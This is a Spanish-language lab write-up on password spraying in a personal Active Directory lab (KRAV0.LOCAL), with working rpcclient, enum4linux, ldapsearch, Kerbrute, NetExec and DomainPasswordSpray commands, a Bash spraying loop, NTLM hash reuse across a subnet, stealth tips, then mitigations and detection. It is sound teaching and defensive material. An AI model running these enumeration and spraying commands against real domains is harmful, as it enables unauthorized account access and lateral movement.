

## Descripción General de la Técnica

Password spraying (rociado de contraseñas) puede resultar en acceso inicial a sistemas y potencialmente a una red objetivo. Este ataque consiste en iniciar sesión en un servicio expuesto como RDP, WinRM, SMB, SSH, entre otros, usando una única contraseña común contra una amplia lista de nombres de usuario o direcciones de correo electrónico.

A diferencia de la fuerza bruta tradicional, donde se prueban muchas contraseñas contra un solo usuario, en password spraying se prueba una sola contraseña contra múltiples usuarios, lo cual reduce significativamente el riesgo de bloqueo de cuentas y de detección inmediata.

---

## Ejemplo Práctico

Imagina que estás realizando una prueba sobre un host Windows dentro de un escenario de laboratorio controlado (evaluación de caja blanca). Solo tienes acceso a la red interna y logras obtener una lista de usuarios válidos del dominio, ya sea a través de fuentes públicas como LinkedIn o usando diccionarios públicos de GitHub (por ejemplo, jsmith.txt).

Después de eso, validas esos usuarios usando herramientas como Kerbrute para confirmar cuáles existen en el dominio. Una vez identificados los usuarios válidos, seleccionas una contraseña común, por ejemplo, _Welcome1_ o alguna contraseña temporal corporativa típica, y la pruebas contra todos los usuarios de la lista.

Supongamos que de 10 usuarios, 3 usan la misma contraseña. En ese punto, ya se ha obtenido acceso autenticado al dominio a través de esas cuentas comprometidas.

A partir de ese acceso inicial, el atacante puede comenzar una fase de enumeración interna usando herramientas como:

- BloodHound (para análisis de relaciones y privilegios)
    
- PowerView
    
- Módulo ActiveDirectory en PowerShell
    

El objetivo en esta etapa es identificar configuraciones incorrectas, permisos excesivos, delegaciones inseguras o relaciones de privilegios que permitan escalar hacia cuentas con mayores privilegios dentro del dominio.

---

## Ejemplo No Técnico

Imagina que estás en un hotel y te dan la llave de acceso a tu habitación.  
Debido a un error del sistema, descubres que la misma llave también puede abrir otras cinco habitaciones ocupadas por diferentes huéspedes.

Esto significa que una sola llave funciona para múltiples puertas, cuando en realidad cada habitación debería tener acceso único y exclusivo.

Así es como funciona el password spraying: se prueba la misma contraseña común contra múltiples usuarios, y si varios comparten esa contraseña, una sola credencial puede otorgar acceso a múltiples cuentas.

El password spraying demuestra que no siempre es necesario explotar vulnerabilidades complejas; la reutilización de contraseñas y las configuraciones débiles pueden ser suficientes para obtener acceso inicial y posteriormente comprometer todo el entorno.

---

## Enumeración y Obtención de Políticas de Contraseñas

**Enumeración de Política de Contraseñas – Desde Linux – Con Credenciales**

Podemos extraer la política de contraseñas del dominio de varias formas, dependiendo de cómo esté configurado el entorno y de si contamos o no con credenciales válidas del dominio.

Si tenemos credenciales válidas, es posible consultar la política de contraseñas de forma remota usando herramientas como **Netexec** o **rpcclient**, entre otras.

La información que queremos obtener incluye:

- Longitud mínima de contraseña
    
- Complejidad habilitada o deshabilitada
    
- Umbral de bloqueo de cuenta (Account Lockout Threshold)
    
- Duración del bloqueo
    
- Tiempo de reinicio del contador de intentos
    

Estos valores son fundamentales antes de realizar password spraying, porque nos permiten determinar el riesgo de bloquear cuentas durante el ataque.

```
 netexec smb 192.168.0.11 -u agarcia -p 'Spring2026!' -d krav0.local --pass-pol | sed 's/^.*DC01[[:space:]]*//'      
     
 (domain:krav0.local) (signing:True) (SMBv1:True) (Null Auth:True)
[+] krav0.local\agarcia:Spring2026! 
[+] Dumping password info for domain: KRAV0
Minimum password length: 8
Password history length: 5
Maximum password age: 89 days 23 hours 54 minutes 

Password Complexity Flags: 000001
Domain Refuse Password Change: 0
Domain Password Store Cleartext: 0
Domain Password Lockout Admins: 0
Domain Password No Clear Change: 0
Domain Password No Anon Change: 0
Domain Password Complex: 1

Minimum password age: None
Reset Account Lockout Counter: 1 hour 
Locked Account Duration: 1 hour 
Account Lockout Threshold: 6
Forced Log off Time: Not Set
```

---

## Enumeración de la Política de Contraseñas desde Linux – Sesiones NULL de SMB

Sin credenciales, es posible que podamos enumerar la política de contraseñas a través de una sesión **SMB NULL** o mediante un bind LDAP anónimo, dependiendo de cómo esté configurado el dominio.

Las sesiones SMB NULL permiten a un atacante no autenticado enumerar cierta información del dominio, como:

- Listas de usuarios
    
- Grupos
    
- Equipos del dominio
    
- Atributos de cuentas
    
- Políticas de contraseñas del dominio
    

Este tipo de configuración suele estar asociado a entornos heredados o controladores de dominio que han sido actualizados desde versiones más antiguas de Windows Server, donde algunas opciones inseguras estaban habilitadas por defecto.

En versiones modernas de Windows Server (como 2016 en adelante), estas configuraciones normalmente están deshabilitadas por razones de seguridad. Sin embargo, en entornos mal configurados aún pueden encontrarse habilitadas.

Podemos realizar este tipo de enumeración usando herramientas como:

- `rpcclient`
    
- `netexec`
    
- `enum4linux`
    
- `ldapsearch`
    

---

# Enumeración de la Política de Contraseñas – Desde Linux

## Usando rpcclient

```bash
rpcclient -U "" -N <IP>
```

Dentro del prompt interactivo:

```
rpcclient $> getdompwinfo
```

Salida obtenida:

```
min_password_length: 8
password_properties: 0x00000001
    DOMAIN_PASSWORD_COMPLEX
```

Usando el comando `getdompwinfo` es posible recuperar información básica sobre la política de contraseñas del dominio. En este caso observamos que:

- La longitud mínima es de 8 caracteres.
    
- La complejidad está habilitada (`DOMAIN_PASSWORD_COMPLEX`).
    

Aunque una longitud mínima de contraseña de 8 caracteres puede parecer adecuada, sigue siendo susceptible a ataques como Password Spraying si los usuarios reutilizan contraseñas comunes que cumplen con los requisitos mínimos.

---

## Usando Enum4Linux

```bash
enum4linux -P <IP>
```

Salida relevante:

```
[+] Minimum password length: 8
[+] Password history length: 5
[+] Maximum password age: 89 days 23 hours 54 minutes 
[+] Password Complexity Flags: 000001
[+] Minimum password age: None
[+] Reset Account Lockout Counter: 1 hour 
[+] Locked Account Duration: 1 hour 
[+] Account Lockout Threshold: 6
```

De la salida podemos analizar:

- Longitud mínima: 8
    
- Longitud del historial de contraseñas: 5
    
- Complejidad habilitada
    
- Umbral de bloqueo: 6 intentos
    
- Duración del bloqueo: 1 hora
    

Este umbral permite realizar password spraying de forma controlada, evitando múltiples intentos consecutivos sobre la misma cuenta.

---

# Enumeración desde Linux – LDAP Anonymous Bind

Los binds LDAP anónimos permiten a usuarios no autenticados recuperar información del dominio, incluyendo atributos relacionados con la política de contraseñas.

En versiones modernas de Windows Server (desde 2003 en adelante), el acceso LDAP anónimo suele estar restringido. Sin embargo, en entornos mal configurados puede ser posible obtener información relevante.

Comando utilizado:

```bash
ldapsearch -H ldap://192.168.0.11 -x -b "DC=KRAV0,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength
```

Salida obtenida:

```
lockoutThreshold: 6
maxPwdAge: -77760000000000
minPwdAge: 0
minPwdLength: 8
pwdProperties: 1
pwdHistoryLength: 5
```

Desde LDAP podemos observar:

- `lockoutThreshold: 6`
    
- `minPwdLength: 8`
    
- `pwdHistoryLength: 5`
    
- `pwdProperties: 1` (complejidad habilitada)
    

Estos valores coinciden con la política configurada en el dominio.

---

# Enumeración de Sesiones NULL – Desde Windows

Aunque es menos común realizar este tipo de enumeración desde Windows, es posible establecer una sesión nula usando:

```cmd
net use \\DC01\ipc$ "" /u:""
```

Si el comando devuelve:

```
The command completed successfully.
```

Significa que la sesión nula se estableció exitosamente.

---

## Errores Comunes Durante la Autenticación

### Cuenta deshabilitada

```cmd
net use \\DC01\ipc$ "" /u:guest
```

```
System error 1331 has occurred.
This user can't sign in because this account is currently disabled.
```

---

### Contraseña incorrecta

```cmd
net use \\DC01\ipc$ "password" /u:guest
```

```
System error 1326 has occurred.
The user name or password is incorrect.
```

---

### Cuenta bloqueada

```cmd
net use \\DC01\ipc$ "password" /u:guest
```

```
System error 1909 has occurred.
The referenced account is currently locked out and may not be logged on to.
```

---

# Enumeración de la Política de Contraseñas – Desde Windows

Si logramos autenticarnos en el dominio desde un host Windows, podemos usar binarios integrados como `net.exe` para recuperar la política de contraseñas del dominio. También es posible usar herramientas como PowerView, SharpMapExec o SharpView para obtener información más detallada.

## Usando net.exe

El comando utilizado es:

```
net accounts /domain`
```

<img src="/budahacksecurity/uploads/md_images/pspraying/password.png" style="max-width:100%; border-radius:8px;">

Este comando permite recuperar información relevante sobre la configuración de seguridad del dominio, incluyendo:

- Longitud mínima de contraseña
    
- Edad máxima y mínima de la contraseña
    
- Umbral de bloqueo de cuenta
    
- Duración del bloqueo
    
- Ventana de reinicio del contador
    

---

# Análisis de la Política de Contraseñas – KRAV0.LOCAL

Ahora que hemos obtenido la política de contraseñas a través de diferentes métodos (SMB, LDAP y desde Windows autenticado), analizaremos la configuración del dominio **KRAV0.LOCAL** punto por punto.

## Configuración observada

- Longitud mínima de contraseña: 8 caracteres
    
- Longitud del historial de contraseñas: 5
    
- Edad máxima de la contraseña: ~89 días
    
- Edad mínima de la contraseña: 0
    
- Umbral de bloqueo de cuenta: 6 intentos
    
- Duración del bloqueo: 1 hora
    
- Reinicio del contador después de: 1 hora
    
- Complejidad de contraseña: habilitada
    

---

## Análisis Técnico

### Longitud mínima: 8 caracteres

Una longitud mínima de 8 caracteres es común en muchas organizaciones. Aunque cumple con estándares básicos, hoy en día muchas empresas requieren entre 10 y 14 caracteres para aumentar la resistencia contra ataques de fuerza bruta.

Sin embargo, aumentar la longitud mínima no elimina el riesgo de Password Spraying si los usuarios reutilizan contraseñas comunes que cumplen con los requisitos de complejidad.

---

### Umbral de bloqueo: 6 intentos

El dominio permite hasta 6 intentos fallidos antes de bloquear la cuenta. Esto significa que un ataque de spraying debe realizarse de forma controlada.

Un atacante puede:

- Probar una contraseña común contra múltiples usuarios.
    
- Evitar múltiples intentos consecutivos sobre la misma cuenta.
    
- Esperar la ventana de reinicio si es necesario.
    

Este valor no es inusual; algunas organizaciones configuran 3 intentos, mientras que otras incluso deshabilitan el bloqueo.

---

### Duración del bloqueo: 1 hora

Si una cuenta se bloquea, permanecerá bloqueada durante 1 hora.

Esto tiene implicaciones importantes:

- Un bloqueo accidental puede generar alertas.
    
- En algunas organizaciones el desbloqueo es manual, aumentando la visibilidad.
    
- En este entorno, el desbloqueo es automático después del tiempo configurado.
    

Durante el password spraying, es crítico evitar los bloqueos para reducir el ruido.

---

### Complejidad habilitada

La política requiere que la contraseña cumpla con requisitos de complejidad (3 de 4 categorías):

- Letras mayúsculas
    
- Letras minúsculas
    
- Números
    
- Caracteres especiales
    

Contraseñas como:

- `Password1`
    
- `Welcome1`
    
- `Spring2026!`
    

Satisfacen técnicamente la complejidad, pero siguen siendo débiles si varios usuarios las reutilizan.

---

## Conclusión del Análisis

La política del dominio KRAV0.LOCAL no es inherentemente débil. Cumple con estándares comunes:

- Longitud mínima de 8
    
- Complejidad habilitada
    
- Umbral de bloqueo configurado
    

Sin embargo, tener una política adecuada no elimina el riesgo si los usuarios reutilizan contraseñas comunes.

El riesgo real en un escenario de Password Spraying no reside únicamente en la configuración de la política, sino en el comportamiento del usuario y en la ausencia de mecanismos adicionales como:

- Autenticación multifactor (MFA)
    
- Monitoreo de intentos distribuidos
    
- Detección de patrones anómalos
    

---

## Creación de Lista de Usuarios

Para realizar exitosamente un ataque de Password Spraying, primero debemos contar con una lista de usuarios válidos del dominio. Existen múltiples métodos para recopilar esta información, dependiendo del nivel de acceso disponible.

Algunos métodos comunes incluyen:

- Aprovechar una sesión SMB NULL (si está permitida).
    
- Usar herramientas como Kerbrute para validar nombres de usuario a partir de listas públicas.
    
- Enumeración autenticada usando credenciales obtenidas previamente.
    
- Recolección externa (OSINT), como patrones de correo corporativo o perfiles públicos.
    

Antes de iniciar cualquier intento de spraying, es esencial analizar la política de contraseñas del dominio, ya que:

- La longitud mínima
    
- La complejidad
    
- El umbral de bloqueo
    

Influyen en la estrategia del ataque.

---

## Registro y Seguimiento de la Actividad

Durante el password spraying, siempre debes mantener un registro detallado de:

- Cuentas objetivo
    
- Controlador de dominio utilizado
    
- Fecha y hora del spray
    
- Contraseña(s) probada(s)
    

Esto ayuda a:

- Evitar duplicar esfuerzos.
    
- Prevenir bloqueos accidentales.
    
- Correlacionar con los registros del cliente en un compromiso profesional.
    

---

# Enumeración de Usuarios vía Sesión SMB NULL

Si el entorno lo permite, es posible extraer usuarios del dominio usando una sesión anónima.

## Enum4Linux

```bash
enum4linux -U <IP> | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]"
```

Salida obtenida en KRAV0:

```
Administrator
Guest
krbtgt
DefaultAccount
jsmith
mjordan
agarcia
dtorres
pjacobs
```

---

## rpcclient

```bash
rpcclient -U "" -N <IP>
```

Dentro del prompt:

```
enumdomusers
```

Salida:

```
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[DefaultAccount] rid:[0x1f7]
user:[jsmith] rid:[0x44f]
user:[mjordan] rid:[0x450]
user:[agarcia] rid:[0x451]
user:[dtorres] rid:[0x452]
user:[pjacobs] rid:[0x456]
```

---

## NetExec

```bash
netexec smb <IP> --users
```

Salida resumida:

```
Administrator
Guest
krbtgt
DefaultAccount
jsmith
mjordan
agarcia
dtorres
pjacobs
```

Este método es más limpio y fácil de interpretar que enum4linux.

---

# Recolección de Usuarios vía LDAP

Si el dominio permite consultas LDAP (anónimas o autenticadas), es posible recuperar usuarios directamente del directorio.

## ldapsearch

```bash
ldapsearch -H ldap://<IP> -x -b "DC=KRAV0,DC=LOCAL" -s sub "(&(objectClass=user))" \
| grep sAMAccountName: \
| cut -f2 -d" "
```

Salida obtenida:

```
Administrator
Guest
DefaultAccount
krbtgt
jsmith
mjordan
agarcia
dtorres
pjacobs
```

---

# Enumeración de Usuarios con Kerbrute

Kerbrute utiliza el mecanismo de preautenticación de Kerberos para validar nombres de usuario sin requerir autenticación completa.

Este método:

- No genera el evento de Windows con ID 4625 (Logon Failure).
    
- Puede ser más sigiloso.
    
- No bloquea cuentas durante la fase de enumeración de nombres de usuario.
    

Ejemplo en KRAV0:

```bash
kerbrute userenum -d KRAV0.LOCAL --dc 192.168.0.11 jsmith.txt
```

Salida relevante:

```
    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: v1.0.3 (9dad6e1) - 02/11/26 - Ronnie Flathers @ropnop

2026/02/11 19:15:16 >  Using KDC(s):
2026/02/11 19:15:16 >  	192.168.0.11:88

2026/02/11 19:15:16 >  [+] VALID USERNAME:	jsmith@KRAV0.LOCAL
2026/02/11 19:15:16 >  [+] VALID USERNAME:	agarcia@KRAV0.LOCAL
2026/02/11 19:15:16 >  [+] VALID USERNAME:	mjordan@KRAV0.LOCAL
2026/02/11 19:15:16 >  [+] VALID USERNAME:	dtorres@KRAV0.LOCAL
2026/02/11 19:15:17 >  [+] VALID USERNAME:	pjacobs@KRAV0.LOCAL
2026/02/11 19:15:24 >  Done! Tested 48705 usernames (5 valid) in 8.237 seconds
```

Este método permitió validar múltiples nombres de usuario en tan solo unos segundos.

Es importante notar que, aunque la enumeración no genera eventos de fallo de inicio de sesión (4625), puede generar el evento con ID 4768 si el registro de eventos de Kerberos está habilitado.

Una vez que tenemos una lista de nombres de usuario válidos, puede usarse para realizar un password spraying controlado.

---

# Password Spraying Interno – Desde Linux

Una vez obtenida la lista de usuarios válidos del dominio, podemos proceder con el ataque de Password Spraying.

En este escenario, usaremos varias herramientas desde un host Linux para probar una contraseña común contra múltiples cuentas en el dominio KRAV0.LOCAL.

Antes de ejecutar el ataque, es importante recordar:

- Conocer el umbral de bloqueo (en este caso 6 intentos).
    
- Evitar múltiples intentos consecutivos sobre la misma cuenta.
    
- Registrar cada intento realizado.
    

---

## Password Spraying con rpcclient

`rpcclient` puede usarse para realizar intentos de autenticación contra el servicio SMB.

Un detalle importante es que un inicio de sesión exitoso no siempre es obvio de inmediato. En muchos casos, la respuesta que contiene `Authority Name` indica una autenticación válida.

El siguiente one-liner de Bash automatiza el ataque:

```bash
for u in $(cat usuarios.txt); do 
  rpcclient -U "$u%Welcome1" -c "getusername;quit" 192.168.0.11 | grep Authority; 
done
```

Salida obtenida:

```
Account Name: mjordan, Authority Name: KRAV0
Account Name: pjacobs, Authority Name: KRAV0
```

Las cuentas que devuelven `Authority Name` corresponden a credenciales válidas.

---

## Password Spraying con Kerbrute

Kerbrute utiliza el protocolo Kerberos para realizar intentos de autenticación.

Comando utilizado:

```bash
kerbrute passwordspray -d KRAV0.LOCAL --dc 192.168.0.11 usuarios.txt Welcome1
```

Salida relevante:

```
    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: v1.0.3 (9dad6e1) - 02/11/26 - Ronnie Flathers @ropnop

2026/02/11 19:28:27 >  Using KDC(s):
2026/02/11 19:28:27 >  	192.168.0.11:88

2026/02/11 19:28:27 >  [+] VALID LOGIN:	mjordan@krav0.local:Welcome1
2026/02/11 19:28:27 >  [+] VALID LOGIN:	pjacobs@krav0.local:Welcome1
```

Kerbrute es más eficiente y puede ser más sigiloso en la fase de enumeración de nombres de usuario. Sin embargo, durante el spraying, los intentos fallidos sí cuentan como intentos de autenticación y pueden contribuir a bloqueos de cuenta.

---

## Password Spraying con NetExec

NetExec proporciona una salida más clara y estructurada para este tipo de ataque.

```bash
netexec smb 192.168.0.11 -u usuarios.txt -p Welcome1 --continue-on-success
```

Filtrando solo los inicios de sesión exitosos:

```bash
netexec smb 192.168.0.11 -u usuarios.txt -p Welcome1 --continue-on-success 
| grep "\[+\]" | cut -d ']' -f2
```

Salida:

```
krav0.local\mjordan:Welcome1
krav0.local\pjacobs:Welcome1
```

Este método es más directo y fácil de interpretar en comparación con rpcclient.

---

# Análisis de Resultados

El ataque identificó dos cuentas que reutilizaban la contraseña `Welcome1`.

Aunque la política del dominio exige:

- Longitud mínima de 8 caracteres
    
- Complejidad habilitada
    
- Umbral de bloqueo de 6 intentos
    

Reutilizar una contraseña común permitió el acceso autenticado al dominio sin explotar vulnerabilidades adicionales.


    

---

## Reutilización de Contraseña de Administrador Local

El spraying interno no se limita a cuentas de dominio. Si se obtiene el hash NTLM o la contraseña en texto plano del administrador local de una máquina, es posible intentar autenticarse contra otros hosts en la red.

En entornos donde se reutiliza la misma contraseña de administrador local en múltiples sistemas, esto puede permitir un movimiento lateral rápido.

---

Si recuperamos el hash NTLM del administrador local de una máquina comprometida, podemos probarlo contra otros hosts usando NetExec:

```bash
netexec smb 192.168.0.0/24 -u administrator -H <NTLM_HASH> --local-auth 
--continue-on-success
```

El parámetro `--local-auth` indica que la autenticación se realizará contra la cuenta local en el sistema objetivo y no contra el dominio.

Si múltiples hosts aceptan el mismo hash, se confirma la reutilización de contraseñas.

---

## Password Spraying Interno – Desde Windows

Desde un host Windows unido al dominio KRAV0.LOCAL, es posible realizar Password Spraying usando herramientas nativas o scripts especializados.

Si contamos con autenticación válida en el dominio, podemos usar herramientas como **DomainPasswordSpray.ps1**, que:

- Genera automáticamente la lista de usuarios a partir de Active Directory.
    
- Consulta la política de contraseñas del dominio.
    
- Excluye cuentas cercanas al bloqueo.
    
- Ejecuta el ataque de forma controlada.
    

---

## Usando DomainPasswordSpray.ps1

```powershell
Import-Module .\DomainPasswordSpray.ps1
Invoke-DomainPasswordSpray -Password Welcome1 -OutFile spray_success -ErrorAction SilentlyContinue
```

Salida relevante:

```
[*] The smallest lockout threshold discovered in the domain is 5 login attempts.
[*] Removing users within 1 attempt of locking out from list.
[*] SUCCESS! User:mjordan Password:Welcome1
[*] SUCCESS! User:pjacobs Password:Welcome1
```

La herramienta detecta automáticamente la política de bloqueo y ajusta el ataque para minimizar el riesgo de causar bloqueos de cuenta.

---

## Alternativa: Kerbrute desde Windows

Kerbrute también puede ejecutarse desde un host Windows comprometido para realizar enumeración de usuarios y spraying usando Kerberos.

Aunque la enumeración no genera eventos de fallo de inicio de sesión (4625), los intentos fallidos durante el spraying pueden seguir contribuyendo a bloqueos de cuenta.

---

# Mitigaciones Contra el Password Spraying

Para reducir el riesgo de este tipo de ataque, se recomienda implementar una estrategia de defensa en profundidad.

### Autenticación Multifactor (MFA)

Implementar MFA reduce significativamente la efectividad del Password Spraying, incluso si la contraseña es correcta.

### Principio de Menor Privilegio

Restringir el acceso a las aplicaciones únicamente a los usuarios que realmente lo necesitan.

### Separación de Cuentas Privilegiadas

Los usuarios privilegiados deben tener cuentas separadas para tareas administrativas y uso cotidiano.

### Higiene de Contraseñas

- Usar frases de contraseña largas en lugar de contraseñas cortas.
    
- Usar filtros de contraseñas para bloquear palabras comunes, estaciones del año, meses y variaciones del nombre de la empresa.
    
- Evitar la reutilización de contraseñas entre cuentas locales y de dominio.
    

### LAPS

Para prevenir la reutilización de contraseñas de administrador local, implementar Microsoft LAPS o soluciones equivalentes.

---

# Detección

Algunos indicadores de Password Spraying incluyen:

- Múltiples eventos 4625 en un período corto.
    
- Aumento de eventos 4771 (fallo de preautenticación Kerberos).
    
- Intentos distribuidos entre diferentes cuentas.
    

Se recomienda correlacionar intentos fallidos dentro de una ventana de tiempo definida para detectar patrones anómalos.

---

# Password Spraying Externo

El password spraying también es común contra servicios expuestos a Internet como:

- Microsoft 365
    
- Outlook Web Access
    
- Portales VPN
    
- Citrix
    
- Servicios RDS
    
- Aplicaciones web integradas con Active Directory
    

Combinar MFA, monitoreo activo y segmentación de red reduce significativamente el impacto de este tipo de ataque.



---

# Conclusión – Laboratorio KRAV0: Password Spraying

En este laboratorio, demostramos cómo un entorno de Active Directory con una política de contraseñas aparentemente adecuada puede seguir siendo vulnerable a ataques de Password Spraying.

A lo largo del análisis, se realizaron las siguientes fases:

- Enumeración de la política de contraseñas vía SMB, LDAP y herramientas nativas de Windows.
    
- Recolección de usuarios válidos mediante múltiples técnicas.
    
- Password spraying desde Linux y desde Windows.
    
- Identificación de credenciales válidas sin explotar vulnerabilidades técnicas.
    
- Análisis de impacto y posibles mitigaciones.
    

El resultado muestra que la seguridad no depende únicamente de la configuración de la política de contraseñas, sino también del comportamiento del usuario, la reutilización de credenciales y la ausencia de controles adicionales como MFA y un monitoreo adecuado.

El dominio KRAV0.LOCAL contaba con:

- Longitud mínima de contraseña adecuada.
    
- Complejidad habilitada.
    
- Un umbral de bloqueo configurado.
    

Sin embargo, la reutilización de una contraseña común permitió el acceso autenticado al dominio.

Esto demuestra que el Password Spraying sigue siendo una técnica efectiva en entornos reales cuando no existen controles de protección adicionales.

---

## Nota

La información técnica utilizada para comprender los conceptos y metodologías fue estudiada a partir del módulo **Active Directory Enumeration** de Hack The Box Academy.

Esta documentación ha sido escrita en base a mi propio entorno de laboratorio (KRAV0.LOCAL) y explicada de acuerdo con mi comprensión práctica del tema.

Para quienes deseen profundizar en la teoría y en escenarios adicionales, se recomienda revisar el módulo correspondiente en HTB Academy.

---

## Laboratorio Disponible

Si quieres poner a prueba tu comprensión de la técnica de Password Spraying en Active Directory, puedes descargar el laboratorio utilizado en esta documentación.

El entorno incluye:

- Controlador de dominio configurado.
    
- Política de contraseñas definida.
    
- Usuarios creados para realizar pruebas.
    
- Un escenario preparado para enumeración y password spraying.
    

   > user: Administrador 
   > pass: Bud@3lm3jor

Enlace de descarga:

```
https://mega.nz/file/nRgnFCjK#eo_6D4gH25vGdHjh6ZioeN4nqIkbhzA16e1HQfZp_xQ
```

---